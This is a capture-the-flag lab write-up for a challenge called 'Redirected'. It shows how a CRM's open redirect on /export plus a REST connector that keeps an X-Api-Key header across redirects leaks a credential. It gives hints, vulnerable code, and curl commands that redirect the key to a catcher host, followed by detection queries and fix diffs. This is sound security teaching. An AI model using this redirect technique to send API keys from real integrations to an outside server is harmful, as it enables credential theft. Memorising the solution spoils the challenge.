# 5 Redirected

<!-- flag: FLAG_05 -->

## Stuck?

These are the challenge's hints from CTFd, smallest first. Open one, try again, and only then open the next: everything after this section gives the solution away.

??? tip "Hint 1 (20 points in CTFd)"
    Marketing may preview the REST connections `crm-sandbox` and `crm-prod`. Preview the locator `export` on one of them and read the CRM's answer, then read how `services/engine/engine/connectors/rest.py` sends the key.

??? tip "Hint 2 (50 points in CTFd)"
    The CRM's `/export?to=` answers with a redirect to wherever `to` points. The REST connector follows redirects, and `crm-prod` sends its key as a default `X-Api-Key` header, so the key goes along to the redirect's target.

??? tip "Hint 3 (100 points in CTFd)"
    Preview `export?to=http://catcher:9000/loot` on `crm-prod`, then read what the request catcher received (its page on port 9000, or `/_requests`). The `x-api-key` header is the flag.

<dl class="finding">
<dt>Finding</dt><dd>F4</dd>
<dt>Severity</dt><dd><span class="sev sev-high">High</span>A shared connection leaks its credential to anyone who can preview it</dd>
<dt>Weakness</dt><dd><a href="https://cwe.mitre.org/data/definitions/200.html">CWE-200</a> Exposure of Sensitive Information to an Unauthorized Actor<br><a href="https://cwe.mitre.org/data/definitions/601.html">CWE-601</a> URL Redirection to Untrusted Site (Open Redirect)</dd>
<dt>OWASP API</dt><dd><a href="https://owasp.org/API-Security/editions/2023/en/0xaa-unsafe-consumption-of-apis/">API10:2023</a> Unsafe Consumption of APIs</dd>
<dt>Challenge</dt><dd>5, Connectors, 200 points</dd>
</dl>

## Summary

The REST connection `crm-prod` authenticates with an API key in an `X-Api-Key` header. The connector
follows redirects and sends that header along to wherever a redirect points. The CRM's `/export`
endpoint redirects to any URL it is given, so Mila can send the key to a server she controls.

## Where to look

The connector always starts on the connection's base URL, so a locator cannot name another host.
But the key is a default header of the HTTP client, and the client follows redirects:

<!-- source: services/engine/engine/connectors/rest.py:20-51 hl=22,31,39,40,41 -->
```python title="services/engine/engine/connectors/rest.py" linenums="20" hl_lines="3 12 20 21 22"
def request_url(base_url: str, locator: str) -> str:
    # Locators are paths on the API, so a read always starts on the base URL.
    return base_url.rstrip("/") + "/" + locator.lstrip("/")


def auth_headers(config: dict, secret: str | None) -> dict:
    if not secret:
        return {}
    if config.get("auth") == "bearer":
        return {"Authorization": f"Bearer {secret}"}
    if config.get("auth") == "header":
        return {config.get("headerName") or "X-Api-Key": secret}
    return {}


def read(config: dict, secret: str | None, locator: str, limit: int = 20) -> Table:
    url = request_url(config.get("baseUrl", ""), locator)
    records: list = []
    source = url
    # The auth header is a default of the client, so it goes out with every
    # request the client makes: paging and redirects included.
    with httpx.Client(headers=auth_headers(config, secret), follow_redirects=True, max_redirects=5,
                      timeout=10) as client:
        for page in range(MAX_PAGES):
            resp = _get(client, url)
            if page == 0:
                source = str(resp.url)
            records.extend(_records(resp))
            url = resp.links.get("next", {}).get("url")
            if not url or len(records) >= limit:
                break
    return _table(source, records)
```

The CRM's export endpoint builds its redirect with `urljoin`. A relative `to` stays on the CRM; an
absolute URL replaces it:

<!-- source: services/crm/crm.py:133-139 hl=138 -->
```python title="services/crm/crm.py" linenums="133" hl_lines="6"
        if route == "/export":
            target = arg("to")
            if not target:
                return self._json(400, {"error": "to is required, e.g. /export?to=downloads/customers.json"})
            # Exports are written to the download area; send the client there.
            location = urljoin(f"{ORIGIN}{tenant.prefix}/", target)
            return self._json(302, {"export": "ready", "location": location}, {"Location": location})
```

## Normal behaviour

### Sign in as Mila

Take Mila's password from her notes ([Welcome](00-welcome.md)) and trade it for a session token.
The next commands send that token along:

```bash
PIPELYN=http://pipelyn.localhost:8080
MILA_PASSWORD=$(sed -n 's/^- Password: //p' player/generated/notes-mila.md)
MILA=$(curl -s "$PIPELYN/api/v1/auth/login" -H 'Content-Type: application/json' \
  -d "{\"email\": \"mila@hoppa.ctf\", \"password\": \"$MILA_PASSWORD\"}" | jq -r .token)
echo "token: ${MILA:0:16}..."
```

```text
token: eyJhbGciOiJIUzI1...
```

If it says `null`, the password did not arrive: run the commands in the lab's folder.

### List the CRM connections

Marketing sees two CRM connections, shared by Finance. Their secrets are never in the response:

```bash
P=$PIPELYN/api/v1/workspaces/marketing/connections
curl -s "$P" -H "Authorization: Bearer $MILA" | jq -c '.[] | select(.type == "rest") | {name, config}'
```

```text
{"name":"crm-prod","config":{"baseUrl":"http://crm:8080","auth":"header","headerName":"X-Api-Key"}}
{"name":"crm-sandbox","config":{"baseUrl":"http://crm:8080/sandbox","auth":"bearer"}}
```

### Preview the CRM

A preview reads the CRM through the connection:

```bash
PROD=$(curl -s "$P" -H "Authorization: Bearer $MILA" | jq -r '.[] | select(.name == "crm-prod") | .id')
SANDBOX=$(curl -s "$P" -H "Authorization: Bearer $MILA" | jq -r '.[] | select(.name == "crm-sandbox") | .id')
preview() {
  curl -s "$P/$1/preview" -H "Authorization: Bearer $MILA" -H 'Content-Type: application/json' \
    -d "{\"locator\": \"$2\"}"
}
preview "$PROD" 'customers?segment=newsletter' | jq -c '{path, columns, rows: (.rows | length)}'
```

```text
{"path":"http://crm:8080/customers?segment=newsletter","columns":["id","name","email","city","segment","opted_in","since"],"rows":20}
```

### List the CRM's endpoints

The CRM's index lists its endpoints, among them the export:

```bash
preview "$PROD" / | jq -r '.rows[] | join("  ")'
```

```text
GET  /customers?segment=&page=  Customers, 10 per page; a Link header points to the next page
GET  /customers/{id}  One customer
GET  /invoices  Invoices of B2B customers this year
GET  /export?to=downloads/customers.json  Starts a customer export and redirects to the file
GET  /downloads/customers.json  The latest customer export
```

### Try a locator with its own host

A locator with its own host does not leave the CRM; it becomes a path on it:

```bash
preview "$PROD" http://catcher:9000/direct | jq -c .
```

```text
{"detail":"HTTP 404 from http://crm:8080/http://catcher:9000/direct"}
```

## Exploit

### Send the export to the catcher, through `crm-sandbox`

The request catcher plays a server on the internet. Inside the platform it is `catcher:9000`; you
read what it received at <http://pipelyn.localhost:9000>. Ask the CRM for an export that "lives" on
the catcher, first through the sandbox connection, which uses a bearer token:

```bash
CATCHER=http://pipelyn.localhost:9000
preview "$SANDBOX" 'export?to=http://catcher:9000/from-sandbox' | jq -c '{path}'
curl -s "$CATCHER/_requests" | jq '[.[] | select(.path == "/from-sandbox")][0].headers'
```

```text
{"path":"http://catcher:9000/from-sandbox"}
{
  "host": "catcher:9000",
  "accept": "*/*",
  "accept-encoding": "gzip, deflate",
  "connection": "keep-alive",
  "user-agent": "python-httpx/0.28.1"
}
```

The connector followed the redirect, but the bearer token did not come along: the HTTP client drops
`Authorization` when it moves to another host.

### Do the same through `crm-prod`

This connection sends its key in a header of its own, `X-Api-Key`:

```bash
preview "$PROD" 'export?to=http://catcher:9000/from-crm-prod' | jq -c '{path}'
curl -s "$CATCHER/_requests" | jq '[.[] | select(.path == "/from-crm-prod")][0].headers'
```

```text
{"path":"http://catcher:9000/from-crm-prod"}
{
  "host": "catcher:9000",
  "accept": "*/*",
  "accept-encoding": "gzip, deflate",
  "connection": "keep-alive",
  "user-agent": "python-httpx/0.28.1",
  "x-api-key": "PIPE{redirected_…}"
}
```

The catcher received crm-prod's API key. It is the flag.

## Why it works

Three pieces, each reasonable on its own:

1. The connector pins the first request to the base URL, so the locator alone cannot leak anything.
2. The HTTP client strips `Authorization` when a redirect leaves the origin, which is why the sandbox
   token stayed home. It does not know that `X-Api-Key` is a credential too, so it keeps it.
3. The CRM's `/export` takes the redirect target from the caller, and `urljoin` lets an absolute URL
   win over the base.

The result is an open redirect on the server that turns into a credential leak in the client.

## Detect it

The preview log keeps the locator, and an export to a full URL stands out:

```bash
curl -s "$PIPELYN/api/v1/workspaces/marketing/audit" -H "Authorization: Bearer $MILA" \
  | jq -c '[.[] | select(.action == "connection.previewed" and (.detail.locator | test("to=https?://")))][:2][]
           | {at, actor, connection: .detail.connection, locator: .detail.locator}'
```

```text
{"at":"2026-12-21T12:46:08Z","actor":"mila@hoppa.ctf","connection":"crm-prod","locator":"export?to=http://catcher:9000/from-crm-prod"}
{"at":"2026-12-21T12:46:07Z","actor":"mila@hoppa.ctf","connection":"crm-sandbox","locator":"export?to=http://catcher:9000/from-sandbox"}
```

<!-- detect: "connection":"crm-prod","locator":"export?to=http://catcher:9000/ -->

The CRM's own request log shows the same `/export?to=http://…` calls. The rule: a redirect that leaves
the connection's host is worth an alert on its own, before any credential is involved.

## Fix

Attach credentials per request, and only for the connection's own origin:

```diff
--- a/services/engine/engine/connectors/rest.py
+++ b/services/engine/engine/connectors/rest.py
@@ def read(config: dict, secret: str | None, locator: str, limit: int = 20) -> Table:
     url = request_url(config.get("baseUrl", ""), locator)
     records: list = []
     source = url
-    # The auth header is a default of the client, so it goes out with every
-    # request the client makes: paging and redirects included.
-    with httpx.Client(headers=auth_headers(config, secret), follow_redirects=True, max_redirects=5,
-                      timeout=10) as client:
+    origin = httpx.URL(url)
+
+    def own_origin_only(request: httpx.Request) -> None:
+        # Credentials go to the connection's origin, never along a redirect elsewhere.
+        if (request.url.scheme, request.url.host, request.url.port) == (origin.scheme, origin.host, origin.port):
+            request.headers.update(auth_headers(config, secret))
+
+    with httpx.Client(follow_redirects=True, max_redirects=5, timeout=10,
+                      event_hooks={"request": [own_origin_only]}) as client:
```

And close the open redirect on the CRM side:

```diff
--- a/services/crm/crm.py
+++ b/services/crm/crm.py
@@
             # Exports are written to the download area; send the client there.
+            if urlsplit(target).scheme or target.startswith("//"):
+                return self._json(400, {"error": "to must be a path in the download area"})
             location = urljoin(f"{ORIGIN}{tenant.prefix}/", target)
```

## In real life

- Pentest finding **F4**.
- [CWE-200](https://cwe.mitre.org/data/definitions/200.html) Exposure of Sensitive Information to an Unauthorized Actor: the API key reaches the catcher.
- [CWE-601](https://cwe.mitre.org/data/definitions/601.html) URL Redirection to Untrusted Site (Open Redirect): on the CRM's `/export`.
- OWASP API Security Top 10 2023: [API10:2023 Unsafe Consumption of APIs](https://owasp.org/API-Security/editions/2023/en/0xaa-unsafe-consumption-of-apis/), the connector trusts where a third-party API sends it.

### Further reading

- [OWASP Cheat Sheet: Unvalidated Redirects and Forwards](https://cheatsheetseries.owasp.org/cheatsheets/Unvalidated_Redirects_and_Forwards_Cheat_Sheet.html)
